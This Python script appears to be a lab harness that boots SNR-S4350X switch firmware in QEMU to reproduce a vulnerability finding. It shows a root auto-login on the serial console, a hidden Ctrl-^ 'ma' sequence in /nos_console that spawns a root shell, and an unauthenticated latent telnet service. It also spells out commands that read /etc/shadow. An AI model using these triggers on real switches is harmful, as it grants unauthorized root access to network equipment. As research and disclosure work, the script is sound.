#!/usr/bin/env python3
"""B14-29 / SNR-S4350X-24(48)FC_V707R401C008 - full-system QEMU driver (serial console session).

What is booted: the vendor ARM64 kernel Image with its built-in initramfs (unchanged), on
qemu-system-aarch64 -M virt (TCG). The only additions are a small -initrd overlay:
 - /etc/init.sh: the vendor file in which the two storage steps that need the board's SPI-NOR
   (/dev/mtdblock3, /dev/mtd1) and eMMC (/dev/mmcblk0p1) are replaced by tmpfs mounts (QEMU has
   no CN9130 NOR/eMMC; without it the vendor script reboots in a loop),
 - b14-ctl.service: a root /bin/sh -i on a SECOND serial port (ttyAMA1) used as a lab control
   channel to inspect processes (instrumentation, not part of the finding),
 - /b14_proc.py, /b14_telnet_client.py: 20-line helper scripts.
Nothing else is patched: PID 1 is the vendor systemd 247, serial-getty@ttyAMA0 is the vendor
unit, /etc/profile, /etc/profile.d/dcn.sh, /nos and /nos_console are the vendor files.

    python3 -I console_session.py overlay <rootfs> <work>/emu
    python3 -I console_session.py run     <work> <work>/emu <firmware_sha256>
"""
import os
import re
import shlex
import signal
import socket
import subprocess
import sys
import threading
import time
from pathlib import Path

MARK = "__B14_END__"
POLL = [0]
CLIENT = r'''
import socket, sys, time
host, port, cmd = sys.argv[1], int(sys.argv[2]), sys.argv[3]
s = socket.create_connection((host, port), timeout=5)
def drain(t):
    end = time.time() + t; out = b""
    while time.time() < end:
        try:
            c = s.recv(4096)
        except socket.timeout:
            break
        if not c:
            break
        out += c
    return out
first = drain(2)
print("client: no login / no password sent; first bytes from server = %r" % first)
s.sendall(cmd.encode() + b"\n")
out = drain(5)
print("client: sent %r -> %d bytes:" % (cmd, len(out)))
sys.stdout.write(out.decode("utf-8", "replace").replace("\r\n", "\n"))
s.close()
'''
PROC = r'''
import os
for pid in sorted(os.listdir("/proc"), key=lambda x: int(x) if x.isdigit() else 0):
    if not pid.isdigit():
        continue
    try:
        cmd = open("/proc/%s/cmdline" % pid, "rb").read().replace(b"\0", b" ").decode(errors="replace").strip()
    except OSError:
        continue
    if not any(k in cmd for k in ("sh", "nos_console", "agetty", "login", "telnetd")):
        continue
    st = dict(l.split(":", 1) for l in open("/proc/%s/status" % pid).read().splitlines() if ":" in l)
    try:
        fd0 = os.readlink("/proc/%s/fd/0" % pid)
    except OSError:
        fd0 = "?"
    print("pid=%-5s ppid=%-5s uid=%-3s stdin=%-12s cmd=%s" % (
        pid, st["PPid"].strip(), st["Uid"].split()[0], fd0, cmd[:48]))
'''
# The vendor /nos_console client connect()s to the NOS CLI server at 127.0.0.1:8686
# (htons(8686) = 0xEE21, main+0x7c) and retries
# every second. In QEMU /nos has crashed (no switch silicon), so a stand-in peer is started from
# the control channel just to let the unmodified client reach its stdin loop.
FAKE_NOS = ("python3 -c 'import socket,time;s=socket.socket();"
            "s.setsockopt(socket.SOL_SOCKET,socket.SO_REUSEADDR,1);"
            "s.bind((\"127.0.0.1\",8686));s.listen(1);c,a=s.accept();time.sleep(900)' &")
CTL_UNIT = (b"[Unit]\nDescription=B14-29 lab control channel (2nd serial port; instrumentation, "
            b"not part of the firmware)\nAfter=multi-user.target\n\n[Service]\n"
            b"TTYPath=/dev/ttyAMA1\nStandardInput=tty-force\nStandardOutput=tty\n"
            b"StandardError=tty\nTTYReset=no\nExecStart=/bin/sh -i\n")


def pack_newc(entries):
    """Minimal newc (cpio -H newc) writer: entries = [(path, mode, data)] (symlink: data=target)."""
    out = bytearray()
    ino = 1
    for path, mode, data in list(entries) + [("TRAILER!!!", 0, b"")]:
        name = path.encode() + b"\0"
        fields = [ino, mode, 0, 0, 1, 0, len(data), 0, 0, 0, 0, len(name), 0]
        out.extend(b"070701" + b"".join(b"%08X" % x for x in fields))
        out.extend(name)
        out.extend(b"\0" * (-len(out) % 4))
        out.extend(data)
        out.extend(b"\0" * (-len(out) % 4))
        ino += 1
    out.extend(b"\0" * (-len(out) % 512))
    return bytes(out)


def cmd_overlay(rootfs, emu):
    emu.mkdir(parents=True, exist_ok=True)
    s = (rootfs / "etc/init.sh").read_bytes()
    a = s.index(b'fs_mount "jffs2"')
    b = s.index(b"if test -e /webs.tar", a)
    s = s[:a] + (b'echo "[lab] volatile /mnt/flash instead of NOR"\n'
                 b"mount -t tmpfs tmpfs /mnt/flash || exit 1\n\n") + s[b:]
    a = s.index(b"if [ -L /sys/class/block/mmcblk0p1 ]")
    b = s.index(b"#/nos &", a)
    s = s[:a] + (b'echo "[lab] volatile /mnt/mmc instead of eMMC"\n'
                 b"mount -t tmpfs tmpfs /mnt/mmc || exit 1\n") + s[b:]
    cpio = pack_newc([
        ("etc/init.sh", 0o100755, s),
        ("b14_telnet_client.py", 0o100644, CLIENT.encode()),
        ("b14_proc.py", 0o100644, PROC.encode()),
        ("etc/systemd/system/b14-ctl.service", 0o100644, CTL_UNIT),
        ("etc/systemd/system/multi-user.target.wants/b14-ctl.service", 0o120777,
         b"../b14-ctl.service"),
    ])
    (emu / "overlay.cpio").write_bytes(cpio)
    (emu / "init.sh.patched").write_bytes(s)
    print("overlay.cpio: %d bytes" % len(cpio))


def clean(b):
    b = re.sub(rb"\x1b\[[0-9;?]*[ -/]*[@-~]", b"", b)      # CSI sequences
    b = re.sub(rb"\x1b[()][0-9A-Za-z]", b"", b)
    b = b.replace(b"\r\n", b"\n").replace(b"\r", b"\n")
    b = re.sub(rb"[\x00-\x08\x0b-\x1f\x7f]", b"", b)
    return b.decode("utf-8", "replace")


class Console:
    def __init__(self, path, rawlog):
        for _ in range(100):
            try:
                self.sk = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)
                self.sk.connect(str(path))
                break
            except (FileNotFoundError, ConnectionRefusedError):
                self.sk.close()
                time.sleep(0.1)
        else:
            raise SystemExit("cannot connect to serial socket " + str(path))
        self.buf = bytearray()
        self.raw = open(rawlog, "wb")
        self.lock = threading.Lock()
        self.dead = False
        threading.Thread(target=self._reader, daemon=True).start()

    def _reader(self):
        while True:
            try:
                c = self.sk.recv(65536)
            except OSError:
                break
            if not c:
                break
            with self.lock:
                self.buf.extend(c)
                self.raw.write(c)
                self.raw.flush()
        self.dead = True

    def wait(self, pattern, timeout):
        rx = re.compile(pattern, re.S)
        end = time.time() + timeout
        while time.time() < end and not self.dead:
            with self.lock:
                m = rx.search(bytes(self.buf))
            if m:
                return m
            time.sleep(0.2)
        raise TimeoutError("timeout waiting for %r" % pattern)

    def since(self, pos=0):
        with self.lock:
            return bytes(self.buf[pos:])


class Session:
    def __init__(self, con, log, name, t0=None):
        self.con = con
        self.log = log
        self.name = name
        self.t0 = t0 if t0 else time.time()
        self.n = 0

    def say(self, line=""):
        stamp = "T+%6.1fs" % (time.time() - self.t0)
        self.log.write("[%s] %s\n" % (stamp, line))
        self.log.flush()
        print("[%s] %s" % (stamp, line), flush=True)

    def poll(self, prefix, tries, note):
        """Repeat `prefix` + a tagged echo until a shell answers (tag printed back as output)."""
        for i in range(tries):
            POLL[0] += 1
            tag = ("B14PR%d" % POLL[0]).encode()
            # output line "<tag>-OK"; the echoed command text (echo "tag"-OK) does not match it
            self.con.sk.sendall(prefix + b"\n" + b'echo "' + tag + b'"-OK\n')
            try:
                self.con.wait(tag + rb"-OK\r?\n", 9)
            except TimeoutError:
                continue
            time.sleep(1.0)
            self.say("%s (after %d attempt(s))" % (note, i + 1))
            return True
        self.say("FAILED: %s" % note)
        self.say(clean(self.con.since())[-4000:])
        return False

    def run(self, cmd, timeout=45):
        self.n += 1
        tag = ("%s%d" % (MARK, self.n)).encode()
        sep = b" " if cmd.rstrip().endswith("&") else b"; "
        self.con.sk.sendall(cmd.encode() + sep + b"echo " + tag + b"$?\n")
        try:
            m = self.con.wait(tag + rb"(\d)\r?\n", timeout)
        except TimeoutError:
            self.say("TIMEOUT: no end marker for this command (see the raw serial log)")
            self.con.sk.sendall(b"\n")
            return ""
        with self.con.lock:
            data = bytes(self.con.buf[:m.start()])
        k = data.rfind(cmd.encode() + sep)         # the echoed command line
        if k < 0:
            k = data.rfind(cmd.encode()[:24])
        if k < 0:                                   # echo wrapped/not echoed: last screen only
            k = max(data.rfind(b"\n", 0, len(data) - 700), 0) - 1
        body = data[data.find(b"\n", k) + 1:]
        rc = m.group(1).decode()
        self.say("[%s] $ %s" % (self.name, cmd))
        out = clean(body).strip("\n")
        for line in out.splitlines():
            self.log.write("        %s\n" % line)
        self.log.write("        (exit status %s)\n\n" % rc)
        self.log.flush()
        print("        " + out.replace("\n", "\n        ") + "\n        (exit %s)\n" % rc, flush=True)
        return out

    def checks(self):
        self.run("id")
        self.run("echo \"this shell: pid=$$ parent_pid=$PPID parent=$(cat /proc/$PPID/comm)\"")
        self.run("tty; uname -srm; cat /proc/device-tree/model; echo")
        self.run("head -n1 /etc/shadow")
        self.run("ls -l /sbin/init")
        self.run("grep -n '^ExecStart' /usr/lib/systemd/system/serial-getty@.service")

    def latent_telnet(self):
        self.run("netstat -lntup 2>/dev/null")
        self.run("echo \"listeners on tcp/23: $(netstat -lnt 2>/dev/null | grep -c ':23 ')\"")
        # ---- latent path: the SysV script that the shipped (systemd) boot path never runs ----
        self.run("/etc/init.d/S50telnet start")
        self.run("sleep 1; netstat -lntp 2>/dev/null | grep ':23 '")
        self.run("/usr/bin/python3 /b14_telnet_client.py 127.0.0.1 23 "
                 "'id; tty; head -n1 /etc/shadow'", timeout=120)
        self.run("ps | grep -e telnetd -e 'ash'")


def interact(con, ctl, log):
    s = Session(con, log, "console ttyAMA0")            # vendor console
    c = Session(ctl, log, "control ttyAMA1", t0=s.t0)   # lab control channel
    con.wait(rb"Started Serial Getty on ttyAMA0", 400)
    s.say('vendor unit printed "Started Serial Getty on ttyAMA0"; no "login:" / "Password:" '
          "prompt follows (serial-getty@.service: agetty -n -a root)")
    if not c.poll(b"", 40, "lab control channel (ttyAMA1, /bin/sh -i from b14-ctl.service) is up: "
                           "multi-user.target reached"):
        return 2
    # /etc/profile.d/dcn.sh, sourced by the auto-login shell: sleep 15, up to 50 x sleep 1,
    # then "/nos &" and "/nos_console" in the foreground of ttyAMA0.
    c.run("i=0; while ! pidof nos_console >/dev/null && [ $i -lt 90 ]; do sleep 2; i=$((i+1)); done; "
          "echo \"nos_console pid=$(pidof nos_console) started $((i*2)) s after the control channel\"", 220)
    c.say("--- lab control channel (ttyAMA1): the vendor processes on the console ---")
    c.run("/usr/bin/python3 /b14_proc.py")
    # /nos_console cannot do its job in QEMU (its peer /nos crashed: no switch silicon). Stop it so
    # that the console returns to the process that started it.
    c.run("kill -9 $(pidof nos_console); sleep 1")
    if not s.poll(b"", 12, "the serial-getty@ttyAMA0 auto-login shell answered on ttyAMA0 "
                           "(no credentials were ever requested)"):
        return 3
    s.say("--- inside the serial-getty@ttyAMA0 auto-login shell (agetty -n -a root -> login -f root -> -sh) ---")
    s.checks()
    # ---- second, independent path to root on the same port: the vendor /nos_console client ----
    s.run(FAKE_NOS, 5)
    s.run("sleep 1; netstat -lnt 2>/dev/null | grep ':8686'")
    # /nos_console runs kill(pid, 0) on the PID in /tmp/nos_pid in sig_ctrl (0x401754) and
    # exits ("nos exit!") when that fails; point it at a live process (the auto-login shell) for this lab run.
    s.run("echo $$ > /tmp/nos_pid; cat /tmp/nos_pid")
    s.con.sk.sendall(b"/nos_console\n")
    time.sleep(3)
    s.say("--- typed: /nos_console   (the vendor console client again, in the foreground of ttyAMA0; lab: "
          "its NOS-side peer 127.0.0.1:8686 is a stand-in TCP listener and /tmp/nos_pid names a live process) ---")
    if s.poll(b"\x1ema", 8, "a shell answered on ttyAMA0 after the 3-byte sequence 0x1e 'm' 'a' (Ctrl-^ ma) "
                            "-> /nos_console main() runs system(\"/bin/sh\"), 0x4022c4"):
        s.say("--- inside the shell spawned by /nos_console ---")
        s.run("id")
        s.run("echo \"this shell: pid=$$ parent_pid=$PPID parent=$(cat /proc/$PPID/comm)\"")
        s.run("ps | grep -e console -e ' sh'")
        s.con.sk.sendall(b"exit\n")
        time.sleep(2)
        c.run("kill -9 $(pidof nos_console); sleep 1")
        time.sleep(2)
        s.say("--- typed: exit   (back to /nos_console, which is then stopped from the control channel: "
              "console is the auto-login shell again) ---")
    s.run("id")
    s.latent_telnet()
    s.say("end of session")
    time.sleep(1)
    return 0


def cmd_run(work, emu, fw_sha):
    log = open(emu / "transcript.txt", "w")
    raw_path = emu / "console_raw.log"
    bootargs = ("console=ttyAMA0,115200 earlycon=pl011,mmio32,0x09000000 loglevel=7 panic=-1 "
                "systemd.show_status=1 systemd.log_target=console systemd.log_color=0")
    sock, csock = emu / "c.sock", emu / "ctl.sock"
    for f in (sock, csock):
        if f.exists():
            f.unlink()
    argv = ["qemu-system-aarch64", "-name", "B14-29-console", "-machine", "virt,gic-version=3",
            "-cpu", "cortex-a53", "-accel", "tcg", "-smp", "4", "-m", "2048", "-nodefaults",
            "-display", "none", "-monitor", "none", "-nic", "none", "-no-reboot",
            "-kernel", str(work / "Image"), "-append", bootargs,
            "-initrd", str(emu / "overlay.cpio"),
            "-chardev", "socket,id=con0,path=%s,server=on,wait=off" % sock,
            "-serial", "chardev:con0",
            "-chardev", "socket,id=ctl0,path=%s,server=on,wait=off" % csock,
            "-serial", "chardev:ctl0"]
    t0 = time.time()
    err = open(emu / "qemu.stderr", "wb")

    def say(line=""):
        stamp = "[%6.1fs] %s" % (time.time() - t0, line)
        log.write(stamp + "\n")
        log.flush()
        print(stamp, flush=True)

    say("=== B14-29 SNR-S4350X-24(48)FC_V707R401C008: full-system QEMU, vendor kernel Image + "
        "built-in initramfs (sha256 of the delivery ZIP %s) ===" % fw_sha)
    say("host: %s, %s" % (os.uname().nodename, subprocess.check_output(
        ["qemu-system-aarch64", "--version"], text=True).splitlines()[0]))
    say("$ " + shlex.join(argv))
    qemu = subprocess.Popen(argv, stdin=subprocess.DEVNULL, stdout=subprocess.DEVNULL, stderr=err)
    rc = 1
    try:
        con = Console(sock, raw_path)
        ctl = Console(csock, emu / "ctl_raw.log")
        say("serial console ttyAMA0 (console_raw.log) and lab control port ttyAMA1 (ctl_raw.log) "
            "attached through private UNIX sockets")
        con.wait(rb"\[lab\] volatile /mnt/flash instead of NOR", 120)
        say("vendor /etc/init.sh running (only lab change: tmpfs instead of NOR/eMMC mounts)")
        rc = interact(con, ctl, log)
    finally:
        say("terminating the VM (SIGTERM to qemu pid %d)" % qemu.pid)
        qemu.send_signal(signal.SIGTERM)
        try:
            qemu.wait(timeout=20)
        except subprocess.TimeoutExpired:
            qemu.kill()
            qemu.wait()
        err.close()
        say("qemu exit code %d; raw serial logs: console_raw.log (%d bytes), ctl_raw.log" % (
            qemu.returncode, raw_path.stat().st_size if raw_path.exists() else 0))
        log.close()
    return rc


if __name__ == "__main__":
    if sys.argv[1] == "overlay":
        cmd_overlay(Path(sys.argv[2]), Path(sys.argv[3]))
    else:
        sys.exit(cmd_run(Path(sys.argv[2]), Path(sys.argv[3]), sys.argv[4]))
